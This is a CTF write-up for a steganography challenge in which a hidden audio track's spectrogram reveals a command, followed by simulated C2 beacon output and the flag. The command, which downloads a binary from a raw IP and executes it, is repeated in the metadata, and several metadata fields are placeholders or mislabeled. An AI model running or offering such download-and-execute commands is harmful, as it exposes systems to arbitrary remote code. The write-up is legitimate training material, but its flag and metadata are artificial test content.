---
title: "Sorry, you're NOT a sigma!"
contest: "CIT-CTF-2025"
year: "2025"
difficulty: "medium"
vuln_type: "crypto_hash"
attack_chain: "curl -s http://23.179.17.40:6969/roar /tmp/roar && chmod +x /tmp/roar && /tmp/roar → [*] Initializing beacon..."
key_payload: "curl -s http://23.179.17.40:6969/roar /tmp/roar && chmod +x /tmp/roar && /tmp/roar"
one_liner: "Sorry, you're NOT a sigma!"
lesson: "|"
quality: "medium"
full_path: "CIT-CTF-2025-Sorry, you're NOT a sigma!.full.md"
meta_path: "CIT-CTF-2025-Sorry, you're NOT a sigma!.meta.md"
images_removed: true
images_removed_count: 0
schema_version: "v3.1.0-GitHub-Import"
summary: "Sorry, you're NOT a sigma!"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 2
images_count: 0
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/ctf-cit/CIT-CTF-2025/blob/main/steg/not_a_sigma/not_a_sigma.md"
wp_author: "ctf-cit"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（CIT-CTF-2025）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: CIT-CTF-2025"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# Sorry, you're NOT a sigma!

# Sorry, you're NOT a sigma!

The lion says solve this challenge. You seem to have a good **track** record at doing so.

**SHA256:** `66591540e5dd8e925128513d1ca0810118350c822429e4e8c1d1a98b7d8924f3`


## Solution

By loading the `.mp4` file into a program such as Audacity, you can see there are two audio tracks in the file, however, you only hear one when viewing the file using a media player. When choosing the second audio track, you can then view the spectrogram for the hidden distorted audio which visually contains the following command within the spectrogram:

```
curl -s http://23.179.17.40:6969/roar /tmp/roar && chmod +x /tmp/roar && /tmp/roar
```

The above command downloads a binary and then executes it on your system which should output something similar into your terminal over the span of around 10 seconds:

```
[*] Initializing beacon...
[*] Beacon attempt 1: phoning home...
[-] No response from C2 server.
[*] Beacon attempt 2: phoning home...
[-] No response from C2 server.
[*] Beacon attempt 3: phoning home...
[-] No response from C2 server.
[*] Beacon attempt 4: phoning home...
[-] No response from C2 server.
[*] Beacon attempt 5: phoning home...
[-] No response from C2 server.
[*] Beacon attempt 6: phoning home...
[-] No response from C2 server.
[*] Beacon attempt 7: phoning home...
[+] Beacon successfully reached C2 on attempt 7.
[*] Downloading payload...
[*] Decrypting response...
[+] Flag received:
CIT{wh3n_th3_l10n_sp34k5_y0u_l1st3n}
```

No, it is not actually a C2 beacon.

## Flag

> `CIT{wh3n_th3_l10n_sp34k5_y0u_l1st3n}`